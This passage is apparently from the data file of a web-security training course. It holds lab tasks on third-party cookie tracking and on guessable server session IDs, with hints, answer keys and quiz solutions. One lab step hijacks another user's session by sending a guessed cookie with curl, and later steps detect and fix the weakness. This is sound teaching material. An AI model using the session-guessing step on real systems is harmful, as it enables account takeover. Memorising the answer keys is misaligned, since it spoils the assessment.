<code>chat_name</code> does your browser have now?"},{id:"key",title:"`Storage` has a new column: `Partition Key`. What stands there for the cookie from the tide table?",type:"answer_submitted",prompt:"Address",accept:["https://tide-table.example","tide-table.example"],see:{t:"Partitioned: one jar per site",id:"s-partitioned-one-jar-per-site"},near:[{k:"ans",v:"https://sea-kitchen.example",html:"This is the other one. Look at the second line."},{k:"ans",v:"https://chat-dock.example",html:"This is the owner of the cookie. The key is the site around it."}],hints:["Look at the last columns of the table. Scroll to the right if the window is small.","The line of the cookie that you made on the tide table.",'It says <strong><a href="https://tide-table.example" target="_blank" rel="noopener noreferrer">https://tide-table.example</a></strong>.'],learnHtml:"Name, domain and path of the two cookies are the same. Still, the browser keeps them apart. So there must be one more thing that belongs to a cookie: the site around it.",answer:{v:"https://tide-table.example"},titleHtml:"<code>Storage</code> has a new column: <code>Partition Key</code>. What stands there for the cookie from the tide table?"},{id:"click",title:"The block is still on. On the start page of the newspaper, click the advertisement for the fish pie. Look at the address bar: which field carries your number to the cooking page?",type:"answer_submitted",prompt:"Name of the field",accept:["awclid","awclid=","?awclid"],see:{t:"Tracking without cookies",id:"s-tracking-without-cookies"},near:[{k:"ans",v:"page",html:"That was the picture. Now look into the address bar, after the click."},{k:"ans",v:"_aw",html:"This is the cookie that comes out of it. How is the field in the address called?"}],hints:["Open <code>https://harbour-times.example/</code>, and click the text behind <code>Advertisement:</code>.","You arrive at the fish pie. Read the end of the address.","The field behind the question mark is <strong>awclid</strong>. With <code>Storage</code>, you see that the cooking page has stored it in a cookie of its own."],learnHtml:"Trackers did not give up. If the number may not travel in a cookie, it travels in the address. A click on an advertisement goes through the tracker first, and comes out with your number at the end.",answer:{v:"awclid"},titleHtml:"The block is still on. On the start page of the newspaper, click the advertisement for the fish pie. Look at the address bar: which field carries your number to the cooking page?"}],flags:[],quiz:[{id:"q1",prompt:"You read a newspaper. In its page stands a picture of an advertising company. Which cookie is **third-party**?",options:["The cookie of the advertising company","The cookie that you got first","The cookie of the newspaper for your language","The cookie with the longest life"],correct:0,explanation:"The address bar decides. What belongs to the site in the address bar is first-party. Everything else in the page is third-party.",promptHtml:"You read a newspaper. In its page stands a picture of an advertising company. Which cookie is <strong>third-party</strong>?",optionsHtml:["The cookie of the advertising company","The cookie that you got first","The cookie of the newspaper for your language","The cookie with the longest life"],explHtml:"The address bar decides. What belongs to the site in the address bar is first-party. Everything else in the page is third-party."},{id:"q2",prompt:"How can one company know what you read on 1,000 different sites?",options:["A part of each page comes from it, and brings its number back","Its cookie lets it look into your history","It reads the first-party cookies of the other sites","The sites send the lists of their visitors to each other every night"],correct:0,explanation:"Nobody can read foreign cookies. But a picture or script of the company is loaded by each of these pages, and the browser adds the cookie of this company.",promptHtml:"How can one company know what you read on 1,000 different sites?",optionsHtml:["A part of each page comes from it, and brings its number back","Its cookie lets it look into your history","It reads the first-party cookies of the other sites","The sites send the lists of their visitors to each other every night"],explHtml:"Nobody can read foreign cookies. But a picture or script of the company is loaded by each of these pages, and the browser adds the cookie of this company."},{id:"q3",prompt:"What does `Partitioned` do with a cookie of a chat company?",options:["The cookie is cut into small pieces","Each site around it gets its own jar","The cookie is stored twice, for safety","Only the chat company can delete the cookie"],correct:1,explanation:"Inside the newspaper, the chat sees only the cookie that it set inside the newspaper. So it works, but it cannot follow you from site to site.",promptHtml:"What does <code>Partitioned</code> do with a cookie of a chat company?",optionsHtml:["The cookie is cut into small pieces","Each site around it gets its own jar","The cookie is stored twice, for safety","Only the chat company can delete the cookie"],explHtml:"Inside the newspaper, the chat sees only the cookie that it set inside the newspaper. So it works, but it cannot follow you from site to site."},{id:"q4",prompt:"You block third-party cookies. Are you invisible for advertising companies now?",options:["Yes, but only in a private window","Yes, because no request reaches these companies any more","No, because blocked cookies are sent with a delay","No, they still see your address and browser"],correct:3,explanation:"The pictures are still loaded. Address, program, screen size and more together make a fingerprint. Only blocking the requests themselves stops this.",promptHtml:"You block third-party cookies. Are you invisible for advertising companies now?",optionsHtml:["Yes, but only in a private window","Yes, because no request reaches these companies any more","No, because blocked cookies are sent with a delay","No, they still see your address and browser"],explHtml:"The pictures are still loaded. Address, program, screen size and more together make a fingerprint. Only blocking the requests themselves stops this."},{id:"q5",prompt:"In the UK and the EU, a site wants to use advertising cookies. What does the law ask for?",options:["A yes from the visitor before the cookie is set","A yes for each cookie, also for the shopping cart","A line in small letters at the end of the page","A licence from the government"],correct:0,explanation:"The rules on privacy in electronic communication ask for consent first. Cookies that are strictly necessary, such as the cart or the sign-in, need none.",promptHtml:"In the UK and the EU, a site wants to use advertising cookies. What does the law ask for?",optionsHtml:["A yes from the visitor before the cookie is set","A yes for each cookie, also for the shopping cart","A line in small letters at the end of the page","A licence from the government"],explHtml:"The rules on privacy in electronic communication ask for consent first. Cookies that are strictly necessary, such as the cart or the sign-in, need none."}],groups:[{title:"Somebody is always there",checks:["visit","uid","none","own"]},{title:"Your file",checks:["collect","field"]},{title:"Block it",checks:["block","still","chat"]},{title:"One jar per site",checks:["chips","jars","key","click"]}],walk:`<ol>
<li>Open the article. <code>DevTools</code>, <code>Network</code>.</li>
<li>Click <code>ad.svg</code>, tab <code>Cookies</code>.</li>
<li>Read the end of the line <code>Set-Cookie</code>.</li>
<li>Click the first request <code>storm</code>, tab <code>Cookies</code>.</li>
<li>Open the two other sites, then <code>https://pixel.adwave.example/me</code>.</li>
<li>Click <code>ad.svg</code> on the cooking page, tab <code>Payload</code>.</li>
<li>Menu: <code>Block third-party cookies</code>, then <code>Clear all cookies and site data</code>. Open the newspaper.</li>
<li>Open <code>https://pixel.adwave.example/me</code>. Read the last sentence.</li>
<li><code>https://harbour-times.example/help</code>. Type your name into the chat.</li>
<li><code>https://sea-kitchen.example/help</code></li>
<li><code>https://tide-table.example/help</code></li>
<li><code>Storage</code>, <code>Cookies</code>, column <code>Partition Key</code>.</li>
<li><code>https://harbour-times.example/</code>, click the advertisement.</li>
</ol>
`,lessonHtml:`<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>What first-party and third-party mean</li>
<li>How a company follows a browser through many sites</li>
<li>What happens when you block third-party cookies, and what breaks</li>
<li>What a partitioned cookie is</li>
<li>How tracking works without cookies</li>
</ul>
<h2 id="s-first-party-and-third-party">First party and third party</h2>
<p>Open one page of a newspaper, and your browser talks to many servers. The text comes from the newspaper. The advertisement, a font, a counter and a chat window may come from other companies.</p>
<p><strong>The address bar decides:</strong></p>
<div class="md-t"><table>
<thead>
<tr>
<th>Word</th>
<th>Means</th>
<th>In the newspaper</th>
</tr>
</thead>
<tbody><tr>
<td><strong>First party</strong></td>
<td>The site in the address bar</td>
<td><code>harbour-times.example</code></td>
</tr>
<tr>
<td><strong>Third party</strong></td>
<td>Every other site that delivers a part of the page</td>
<td><code>pixel.adwave.example</code></td>
</tr>
</tbody></table></div>
<p>The cookie itself is neither. The same cookie of Adwave is third-party inside the newspaper, and first-party if you open the page of Adwave directly.</p>
<p>A cookie travels with the requests inside foreign pages only if it has <code>SameSite=None; Secure</code>. You know this from the last lab. For a tracker, this is the whole point.</p>
<h2 id="s-how-the-tracking-works">How the tracking works</h2>
<ol>
<li>You open the newspaper. Its page contains a picture from Adwave.</li>
<li>The browser fetches the picture. Adwave answers with <code>Set-Cookie: aw_uid=u-51c0...</code>: your number.</li>
<li>You open a cooking page. It has a picture from Adwave, too.</li>
<li>The browser fetches it, and adds <code>Cookie: aw_uid=u-51c0...</code>.</li>
<li>Adwave writes into the file of this number: likes fish pie.</li>
</ol>
<p>Nobody has read a foreign cookie. The three sites do not talk to each other. Adwave is present on all of them, and gets its own number back each time.</p>
<p>How does Adwave know which page you read? The browser sends the header <code>Referer</code>, but by default only with the name of the site. So the site helps: the address of the picture says it, <code>ad.svg?site=...&amp;page=/fish-pie</code>. Such a picture is often only one point large and invisible. It is called a <strong>tracking pixel</strong>. On most real pages, a script does the same work and collects more.</p>
<p>The number has no name yet. But if you sign in at one of the sites, or order something, the number and the name can be put together. Then the whole old history belongs to a person.</p>
<h2 id="s-blocking-third-party-cookies">Blocking third-party cookies</h2>
<p>All browsers have a switch, but they start differently (state: 2026):</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Browser</th>
<th>Without any setting</th>
</tr>
</thead>
<tbody><tr>
<td>Safari</td>
<td>Blocks third-party cookies, since 2020</td>
</tr>
<tr>
<td>Firefox</td>
<td>Gives every site its own jar, since 2022</td>
</tr>
<tr>
<td>Chrome, Edge</td>
<td>Chrome allows them. You can block them in the settings, and they are blocked in a private window. Edge blocks known trackers</td>
</tr>
</tbody></table></div>
<p>Google wanted to switch them off in Chrome, moved the date several times, and gave the plan up in 2025.</p>
<p>In Tidebrowser, the switch is in the menu: <code>Block third-party cookies</code>. In the DevTools you then see two effects in the tab <code>Cookies</code> of a request: a new cookie is <strong>refused</strong>, and an old one is <strong>held back</strong>.</p>
<p>If you block them, some useful things break as well: a chat window, a video player that knows your settings, or a sign-in that is shared by several sites.</p>
<h2 id="s-partitioned-one-jar-per-site">Partitioned: one jar per site</h2>
<p>There is a middle way. With the attribute <code>Partitioned</code>, the cookie gets a second label: the site around it.</p>
<pre><code>Set-Cookie: chat_name=Lily; Path=/; Secure; HttpOnly; SameSite=None; Partitioned
</code></pre>
<div class="md-t"><table>
<thead>
<tr>
<th>The chat window stands in</th>
<th>The browser uses the jar</th>
</tr>
</thead>
<tbody><tr>
<td><code>sea-kitchen.example</code></td>
<td><code>chat-dock.example</code> inside <code>sea-kitchen.example</code></td>
</tr>
<tr>
<td><code>tide-table.example</code></td>
<td><code>chat-dock.example</code> inside <code>tide-table.example</code></td>
</tr>
</tbody></table></div>
<p>The chat works on both sites. But it gets two different cookies, so it cannot see that you are the same person. The DevTools show the label in the column <code>Partition Key</code>. The technique is also called <strong>CHIPS</strong>, cookies having independent partitioned state. It needs <code>Secure</code>.</p>
<h2 id="s-tracking-without-cookies">Tracking without cookies</h2>
<p>No cookie does not mean no trace.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Way</th>
<th>How it works</th>
<th>What helps</th>
</tr>
</thead>
<tbody><tr>
<td>IP address</td>
<td>It comes with every request</td>
<td>VPN, or blocking the request</td>
</tr>
<tr>
<td><strong>Fingerprint</strong></td>
<td>Browser, screen size, fonts, language, time zone: together almost unique</td>
<td>Browsers that show the same values for everybody</td>
</tr>
<tr>
<td><strong>Marked links</strong></td>
<td>The click goes through the tracker, and your number hangs on the address: <code>?awclid=u-51c0</code></td>
<td>Browsers and extensions that cut off such fields</td>
</tr>
<tr>
<td>Signing in</td>
<td>The same email address in ten shops</td>
<td>A different address for each shop</td>
</tr>
</tbody></table></div>
<p>The marked link is clever. For a moment, the address bar shows the tracker itself. So it is first-party, and may read its own cookie. Then it sends you on. The next site stores the number in a first-party cookie. No block for third-party cookies stops this.</p>
<p>An extension that blocks advertisements goes further than a cookie switch: the request is not sent at all.</p>
<h2 id="s-the-law-in-short">The law, in short</h2>
<p>In the EU, the ePrivacy Directive asks for <strong>consent</strong> before something is stored on your device, unless it is strictly necessary for what you asked for. In the UK, the same rule stands in the PECR. That is why you see so many cookie windows. A box that is already ticked does not count as a yes. The European Court of Justice decided this in 2019, in the case Planet49. The authorities for data protection also ask that saying no is as easy as saying yes.</p>
<p>The cookie for your shopping cart or your sign-in needs no consent. The words cover not only cookies, but everything that is stored on the device, also the storage from the lab &quot;Web storage&quot;.</p>
<p>This is an overview, not legal advice. More about it is in the module &quot;Compliance and standards&quot;.</p>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://developer.mozilla.org/en-US/docs/Web/Privacy/Guides/Third-party_cookies" target="_blank" rel="noopener noreferrer">Third-party cookies, MDN</a></li>
<li><a href="https://developer.mozilla.org/en-US/docs/Web/Privacy/Guides/Privacy_sandbox/Partitioned_cookies" target="_blank" rel="noopener noreferrer">Cookies having independent partitioned state, MDN</a></li>
<li><a href="https://privacysandbox.google.com/blog/privacy-sandbox-next-steps" target="_blank" rel="noopener noreferrer">Google keeps third-party cookies in Chrome, April 2025</a></li>
<li><a href="https://eur-lex.europa.eu/legal-content/EN/TXT/?uri=CELEX:62017CJ0673" target="_blank" rel="noopener noreferrer">Judgment C-673/17, Planet49</a></li>
</ul>
`,module:"15-cookies"},{schema_version:1,id:"05-server-sessions",title:"Sessions on the server",summary:"The cookie holds only a number. Everything else lies on the server, in a file that you can open. Find out why the numbers of the staff portal can be guessed, who has guessed them already, and make them impossible to guess.",track:"core",difficulty:"intermediate",estimated_minutes:50,tags:["sessions","session id","entropy","csprng","logs","linux"],objectives:["Explain what a session is and where its data lies","Say what makes a good session id","Find somebody in the log who guesses ids","End sessions on the server"],standards:{cwe:["CWE-330","CWE-331","CWE-340","CWE-384"],owasp:["A07:2025"],nist:["SP 800-63B"],mitre_attack:["T1539"]},lesson:"lesson.md",desktop:{machine:"linux",world:{admin:!0,host:"bridge01",ip:"10.20.4.60"},kits:["web","cookies"],apps:["tide","terminal","editor","files","guide"],open:["tide","terminal"],banner:!1,notify:{title:"From Paige: who read Lily's profile?",body:"Lily was asleep at two in the night, but the portal says that she was signed in from somewhere else. She did not give her password to anybody. Please look at how our sessions work. You may test everything on bridge01, also with my account. The sudo password is shellschool. For tests: mary, Lantern-Quay-7.",icon:"tide"},web:{sites:[{use:"bridge",counter:1041,oldLog:"probing",settings:{SESSION_ID:"counter",SESSION_IDLE_SECONDS:14400,SESSION_MAX_SECONDS:86400},show:["SESSION_ID","SESSION_ID_BYTES","SESSION_IDLE_SECONDS","SESSION_MAX_SECONDS"],sessions:[{id:1036,user:"martin",ago:52,seen:6,ip:"10.20.4.66"},{id:1040,user:"paige",ago:64,seen:2,ip:"10.20.4.52",agent:"mac"},{id:1041,user:"jason",ago:21,seen:9,ip:"10.20.4.70"}]}],start:"https://bridge.harbourline.lab/login"}},checks:[{id:"sign",title:"Sign in to the portal in Tidebrowser, as `mary` with `Lantern-Quay-7`. Find the cookie `bridge_sid` in `Storage`, and look at its value",type:"simulated_state",condition:"cook(bridge_sid)",see:{t:"What a session is",id:"s-what-a-session-is"},near:[{k:"if",cond:"sentLike(/POST https:\\/\\/bridge\\S+\\/login 401/)",html:"The password was wrong. It is <code>Lantern-Quay-7</code>, with big letters and hyphens."}],hints:["<code>https://bridge.harbourline.lab/login</code>, name <code>mary</code>, password <code>Lantern-Quay-7</code>.","Then <code>DevTools</code>, <code>Storage</code>, <code>Cookies</code>.","The value of <code>bridge_sid</code> is a short number with four digits. That is all."],learnHtml:"You begin as a normal user. After the sign-in, the browser has one cookie from the portal. Look at the value. Does it look like a secret to you?",answer:{steps:["The value of <code>bridge_sid</code> is a short number with four digits.","That is all."]},titleHtml:"Sign in to the portal in Tidebrowser, as <code>mary</code> with <code>Lantern-Quay-7</code>. Find the cookie <code>bridge_sid</code> in <code>Storage</code>, and look at its value"},{id:"file",title:"On the server, every session is a file in `/var/lib/bridge/sessions`. Open the file `1040`. Whose session is it?",detail:"The files belong to the service, so you need sudo",type:"answer_submitted",prompt:"User",accept:["paige","paige riley"],see:{t:"What a session is",id:"s-what-a-session-is"},near:[{k:"ans",v:"martin",html:"That is number 1036. Open the file <code>1040</code>."},{k:"ans",v:"admin",html:"This is the role. Which name stands at <code>user</code>?"},{k:"ans",v:"mary",html:"This is you. Open the file <code>1040</code>, not your own."}],hints:["<code>ls /var/lib/bridge/sessions</code> shows the numbers of all people who are signed in.","The files belong to the service. <code>sudo cat</code> reads them. The password is <code>shellschool</code>.","<code>sudo cat /var/lib/bridge/sessions/1040</code>. The user is <strong>paige</strong>."],learnHtml:"This is the other side. The number is the name of a file, and the file holds everything that the portal knows about this visit. Nothing of it is in the cookie. This is why nobody can change it from outside.",answer:{v:"paige"},titleHtml:"On the server, every session is a file in <code>/var/lib/bridge/sessions</code>. Open the file <code>1040</code>. Whose session is it?",detailHtml:"The files belong to the service, so you need sudo"},{id:"step",title:"Sign in with curl twice: `curl -si -d 'user=mary&password=Lantern-Quay-7' https://bridge.harbourline.lab/login`. By how much does the session number grow?",type:"answer_submitted",prompt:"Number",accept:["1","one"],see:{t:"What makes a good session id",id:"s-what-makes-a-good-session-id"},near:[{k:"ans",v:"2",html:"Did somebody sign in between? Run the command two times directly after each other."}],hints:["Run the command from the task, then press the arrow key up, and run it again.","Compare the numbers behind <code>bridge_sid=</code>.","The second is larger by <strong>1</strong>. It is a counter."],learnHtml:"Two sign-ins, two sessions, two numbers. If you know one, can you say the next one? Compare them. This is the most important question about every session id.",answer:{v:"1"},titleHtml:"Sign in with curl twice: <code>curl -si -d &#39;user=mary&amp;password=Lantern-Quay-7&#39; https://bridge.harbourline.lab/login</code>. By how much does the session number grow?"},{id:"guess",title:"Show how bad this is: ask the portal for `/me` with the session `1040`. No password, and you are Paige",detail:"She has allowed this test",type:"simulated_state",condition:"handLike(/^GET \\/me [\\s\\S]*bridge_sid=1040\\b[\\s\\S]*=>\\n[\\s\\S]*Paige Riley/i)",see:{t:"What makes a good session id",id:"s-what-makes-a-good-session-id"},near:[{k:"if",cond:"handLike(/^GET \\/me [\\s\\S]*unknown-session/)",html:"The portal does not know this number. Is it exactly <code>1040</code>?"},{k:"if",cond:"handLike(/^GET \\/me [\\s\\S]*401/)",html:"You need the cookie: <code>-b &#39;bridge_sid=1040&#39;</code>."},{k:"prog",name:"curl"}],hints:["The option <code>-b</code> of curl sends a cookie.","<code>curl -b &#39;bridge_sid=1040&#39;</code>, and then the address with <code>/me</code>.","<code>curl -b &#39;bridge_sid=1040&#39; https://bridge.harbourline.lab/me</code>"],learnHtml:"If the numbers are counted, the people who came before you have the numbers before yours. Try one. You need no password and no trick. Do this only here, or where you have written permission.",answer:{cmds:["curl -b 'bridge_sid=1040' https://bridge.harbourline.lab/me"]},titleHtml:"Show how bad this is: ask the portal for <code>/me</code> with the session <code>1040</code>. No password, and you are Paige",detailHtml:"She has allowed this test"},{id:"who",title:"Somebody had the same idea. In `/var/log/bridge/app.log`, look for `unknown-session`. Which address tried one number after the other?",type:"answer_submitted",prompt:"IP address",accept:["203.0.113.50"],see:{t:"When somebody guesses",id:"s-when-somebody-guesses"},near:[{k:"ans",v:"10.20.4.70",html:"This address sent one old number, from inside the company. That happens. Who sent dozens?"},{k:"cmd",re:"sudo cat .*app\\.log",fl:"",html:"You may read the log without sudo. But let <code>grep</code> choose the lines."}],hints:["<code>grep unknown-session /var/log/bridge/app.log</code>. Look at the field <code>ip</code>.","Count the addresses: <code>grep unknown-session /var/log/bridge/app.log | grep -o &#39; ip=[0-9.]*&#39; | sort | uniq -c</code>","One line stands alone. All others come from <strong>203.0.113.50</strong>."],learnHtml:"If it was so easy for you, it was easy for others. A visitor with a normal browser never sends a wrong number twice. Somebody who guesses leaves a long trail in the log.",answer:{v:"203.0.113.50"},titleHtml:"Somebody had the same idea. In <code>/var/log/bridge/app.log</code>, look for <code>unknown-session</code>. Which address tried one number after the other?"},{id:"tries",title:"How many wrong numbers did it try?",type:"answer_submitted",prompt:"Number",accept:["47"],see:{t:"When somebody guesses",id:"s-when-somebody-guesses"},near:[{k:"ans",v:"48",html:"One of these lines is from another address, or it is the number that was right. Count only <code>unknown-session</code> from 203.0.113.50."},{k:"ans",v:"49",html:"Count only the lines of the address 203.0.113.50, and only those with <code>unknown-session</code>."}],hints:["<code>grep -c</code> counts lines.","<code>grep -c &#39;unknown-session ip=203.0.113.50 &#39; /var/log/bridge/app.log</code>","There are <strong>47</strong> wrong ones."],learnHtml:"A number for the report. It also shows how little work it was: less than two minutes. Count only the lines of this address.",answer:{v:"47"},titleHtml:"How many wrong numbers did it try?"},{id:"hit",title:"One number was right. The log calls it `new-address`. Whose session was taken over?",type:"answer_submitted",prompt:"User",accept:["lily","lily bright"],see:{t:"When somebody guesses",id:"s-when-somebody-guesses"},near:[{k:"ans",v:"paige",html:"That was you, a moment ago. Look at the line from two in the night."},{k:"ans",v:"mary",html:"Look at the line from two in the night, with the address 203.0.113.50."}],hints:["Look for <code>new-address</code> in the same log.","<code>grep new-address /var/log/bridge/app.log</code>","The user is <strong>lily</strong>. She had forgotten to sign out in the evening."],learnHtml:"Between all the wrong numbers there is one line of another kind. A session that belonged to a computer in the office went on at an address far away. Now you know why Paige wrote to you.",answer:{v:"lily"},titleHtml:"One number was right. The log calls it <code>new-address</code>. Whose session was taken over?"},{id:"random",title:"Repair it: in `/srv/bridge/settings.py`, let the portal make **random** session ids, and restart the service",type:"simulated_state",condition:"setting(bridge, SESSION_ID == random)",see:{t:"What makes a good session id",id:"s-what-makes-a-good-session-id"},near:[{k:"if",cond:"has(/srv/bridge/settings.py, /^SESSION_ID\\s*=\\s*random/m)",html:"The word needs quotes: <code>&quot;random&quot;</code>. Look at <code>journalctl -u bridge -n 20</code>."},{k:"if",cond:'has(/srv/bridge/settings.py, /^SESSION_ID\\s*=\\s*"random"/m)',html:"The file is right. Now restart the service."},{k:"prog",name:"systemctl"}],hints:["<code>sudo nano /srv/bridge/settings.py</code>. The line is <code>SESSION_ID</code>.","<code>SESSION_ID = &quot;random&quot;</code>, with quotes. Then <code>sudo systemctl restart bridge</code>.","<code>sudo sed -i &#39;s/^SESSION_ID = .*/SESSION_ID = &quot;random&quot;/&#39; /srv/bridge/settings.py</code>, then the restart."],learnHtml:"The portal can do it right. Somebody had only chosen the wrong setting, because short numbers look tidy in the log. One word, and a restart.",answer:{cmds:[`sudo sed -i 's/^SESSION_ID = .*/SESSION_ID = "random"/' /srv/bridge/settings.py`,"sudo systemctl restart bridge"]},titleHtml:"Repair it: in <code>/srv/bridge/settings.py</code>, let the portal make <strong>random</strong> session ids, and restart the service"},{id:"bits",title:"Sign in with curl again, and look at the new number. It is written in hex, and each sign holds 4 bits. How many **bits** does it have?",type:"answer_submitted",prompt:"Bits",accept:["128","128 bits","128 bit"],see:{t:"What makes a good session id",id:"s-what-makes-a-good-session-id"},near:[{k:"ans",v:"32",html:"These are the signs. Each of them holds 4 bits."},{k:"ans",v:"16",html:"These are the bytes. Each byte has 8 bits."},{k:"ans",v:"256",html:"Each hex sign holds 4 bits, not 8."}],hints:["Sign in with the curl command again, and count the signs behind <code>bridge_sid=</code>. <code>echo -n TEXT | wc -c</code> counts for you.","There are 32 signs. 32 times 4.","It has <strong>128</strong> bits."],learnHtml:"Look what a real session id is like. Each hex sign stands for 4 bits. More bits mean more possible numbers: one bit more doubles them.",answer:{v:"128"},titleHtml:"Sign in with curl again, and look at the new number. It is written in hex, and each sign holds 4 bits. How many <strong>bits</strong> does it have?"},{id:"old",title:"The old numbers are still valid. End **all** sessions with a short number, by deleting their files",type:"simulated_state",condition:"sess(bridge, weak == 0)",after:"random",see:{t:"Ending sessions",id:"s-ending-sessions"},near:[{k:"cmd",re:"^rm ",fl:"",html:"The files belong to the service. Use <code>sudo rm</code>."},{k:"prog",name:"rm"}],hints:["A session ends when its file is gone. <code>ls /var/lib/bridge/sessions</code> shows which ones are short.","In a file name, <code>?</code> stands for exactly one sign. So <code>????</code> fits all names with four signs.","<code>sudo rm /var/lib/bridge/sessions/????</code>"],learnHtml:"The new setting changes only new sessions. Paige, Martin and Jason still have their short numbers, and the stranger can come back. Many repairs fail at exactly this point.",answer:{cmds:["sudo rm /var/lib/bridge/sessions/????","ls /var/lib/bridge/sessions"]},titleHtml:"The old numbers are still valid. End <strong>all</strong> sessions with a short number, by deleting their files"},{id:"proof",title:"Try the session `1040` once more. The portal must answer with 401",type:"simulated_state",condition:"sinceRawLike(old, /^GET \\/me [\\s\\S]*bridge_sid=1040\\b[\\s\\S]*=>\\nHTTP\\/\\S+ 401/i)",see:{t:"Ending sessions",id:"s-ending-sessions"},near:[{k:"if",cond:"sess(bridge, weak >= 1)",html:"There is still a session with a short number. Delete its file first."},{k:"prog",name:"curl"}],hints:["The same command as before, with <code>1040</code>.","<code>curl -i -b &#39;bridge_sid=1040&#39; https://bridge.harbourline.lab/me</code>"],learnHtml:"Never believe a repair that you have not tested. Use the same command that worked before. This time it has to fail.",answer:{cmds:["curl -i -b 'bridge_sid=1040' https://bridge.harbourline.lab/me"]},titleHtml:"Try the session <code>1040</code> once more. The portal must answer with 401"},{id:"end",title:"Sign in again in Tidebrowser. Then end only the session of `mary`, on the server, and reload the page. The cookie is still there, but nobody knows it any more",type:"simulated_state",condition:"sess(bridge, mary == 0) && cook(bridge_sid) && sinceRawLike(proof, /\\ncookie: ?[^\\n]*bridge_sid=[0-9a-f]{32}[\\s\\S]*=>\\nHTTP\\/\\S+ (303|401)/i)",see:{t:"Ending sessions",id:"s-ending-sessions"},near:[{k:"if",cond:"sess(bridge, mary == 0) && cook(bridge_sid)",html:"Her session is gone. Now reload the page in Tidebrowser."},{k:"if",cond:"sess(bridge, mary >= 2)",html:"Mary has several sessions. Every file with her name must go."},{k:"if",cond:"cook(bridge_sid)",html:"Now delete her session file on the server."}],hints:["Sign in again as mary, in Tidebrowser. Then find the file: <code>sudo grep -l mary /var/lib/bridge/sessions/*</code>","There may be more than one, from your tests with curl. Delete all of them: <code>sudo rm $(sudo grep -l mary /var/lib/bridge/sessions/*)</code>","Then reload the page in Tidebrowser. You land on the sign-in page, and the cookie is still in <code>Storage</code>."],learnHtml:"Last, the other direction. Imagine that Mary has lost her laptop. You cannot reach the browser of the thief. But you do not have to: the session lies on your side.",answer:{cmds:["sudo rm $(sudo grep -l mary /var/lib/bridge/sessions/*)"]},titleHtml:"Sign in again in Tidebrowser. Then end only the session of <code>mary</code>, on the server, and reload the page. The cookie is still there, but nobody knows it any more"}],flags:[],quiz:[{id:"q1",prompt:"Where does a classic web portal keep your name and your role while you are signed in?",options:["In the cache of the browser","On the server, found by the session id","In the header `User-Agent`","In the cookie, in plain text, next to the id"],correct:1,explanation:"The cookie carries only the id. The server looks up the rest. So the visitor cannot change it, and the server can end it at any time.",promptHtml:"Where does a classic web portal keep your name and your role while you are signed in?",optionsHtml:["In the cache of the browser","On the server, found by the session id","In the header <code>User-Agent</code>","In the cookie, in plain text, next to the id"],explHtml:"The cookie carries only the id. The server looks up the rest. So the visitor cannot change it, and the server can end it at any time."},{id:"q2",prompt:"Which session id is a good one?",options:["The hash of the user name","The time of the sign-in, down to the millisecond","A number that grows by a different step each time","16 bytes from the random generator of the system"],correct:3,explanation:"A time or a user name can be guessed, and a hash of a guessable thing is guessable, too. OWASP asks for at least 64 bits that nobody can predict. 128 bits leave a wide margin.",promptHtml:"Which session id is a good one?",optionsHtml:["The hash of the user name","The time of the sign-in, down to the millisecond","A number that grows by a different step each time","16 bytes from the random generator of the system"],explHtml:"A time or a user name can be guessed, and a hash of a guessable thing is guessable, too. OWASP asks for at least 64 bits that nobody can predict. 128 bits leave a wide margin."},{id:"q3",prompt:"Why does the log of the portal hold only a hash of the session id?",options:["The law forbids numbers in log files","Whoever reads the log could use the real id","The real id is too long for one line","A hash can be turned back faster"],correct:1,explanation:"A session id is as valuable as a password while it lives. With a hash you can still see which lines belong together, but nobody can sign in with it.",promptHtml:"Why does the log of the portal hold only a hash of the session id?",optionsHtml:["The law forbids numbers in log files","Whoever reads the log could use the real id","The real id is too long for one line","A hash can be turned back faster"],explHtml:"A session id is as valuable as a password while it lives. With a hash you can still see which lines belong together, but nobody can sign in with it."},{id:"q4",prompt:"A portal runs on two servers behind a load balancer. Each keeps its sessions in its own memory. What do the users notice?",options:["Their passwords do not work any more","Nothing, because the cookie holds everything","They seem to be signed out again and again","The pages become twice as fast"],correct:2,explanation:"The second server does not know the sessions of the first one. The cure is a shared store, such as a database or Redis, or a load balancer that always chooses the same server for the same person.",promptHtml:"A portal runs on two servers behind a load balancer. Each keeps its sessions in its own memory. What do the users notice?",optionsHtml:["Their passwords do not work any more","Nothing, because the cookie holds everything","They seem to be signed out again and again","The pages become twice as fast"],explHtml:"The second server does not know the sessions of the first one. The cure is a shared store, such as a database or Redis, or a load balancer that always chooses the same server for the same person."},{id:"q5",prompt:"You delete the file of a session on the server. What about the cookie in the browser?",options:["It stays, but it opens nothing any more","It works until the browser is closed","It gets a new number","It is deleted at the same moment"],correct:0,explanation:"The browser does not know what happens on the server. It sends the old number until somebody sets a new one. The server answers as if a stranger had come.",promptHtml:"You delete the file of a session on the server. What about the cookie in the browser?",optionsHtml:["It stays, but it opens nothing any more","It works until the browser is closed","It gets a new number","It is deleted at the same moment"],explHtml:"The browser does not know what happens on the server. It sends the old number until somebody sets a new one. The server answers as if a stranger had come."}],groups:[{title:"A number, and a file behind it",checks:["sign","file","step","guess"]},{title:"Somebody was faster",checks:["who","tries","hit"]},{title:"Impossible to guess",checks:["random","bits","old","proof","end"]}],walk:`<ol>
<li>Sign in, then <code>DevTools</code>, <code>Storage</code>, <code>Cookies</code>.</li>
<li><code>sudo cat /var/lib/bridge/sessions/1040</code></li>
<li>Run the command from the task two times, and compare the numbers behind <code>bridge_sid=</code>.</li>
<li><code>curl -b &#39;bridge_sid=1040&#39; https://bridge.harbourline.lab/me</code></li>
<li><code>grep unknown-session /var/log/bridge/app.log | grep -o &#39; ip=[0-9.]*&#39; | sort | uniq -c</code></li>
<li><code>grep -c &#39;unknown-session ip=203.0.113.50 &#39; /var/log/bridge/app.log</code></li>
<li><code>grep new-address /var/log/bridge/app.log</code></li>
<li><code>sudo nano /srv/bridge/settings.py</code>: <code>SESSION_ID = &quot;random&quot;</code>. Then <code>sudo systemctl restart bridge</code>.</li>
<li>Count the signs behind <code>bridge_sid=</code>, and multiply by 4.</li>
<li><code>sudo rm /var/lib/bridge/sessions/????</code></li>
<li>The command of step 4 again.</li>
<li>Sign in with Tidebrowser. <code>sudo grep -l mary /var/lib/bridge/sessions/*</code>, then <code>sudo rm</code> with this file. Reload the page.</li>
</ol>
`,lessonHtml:`<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
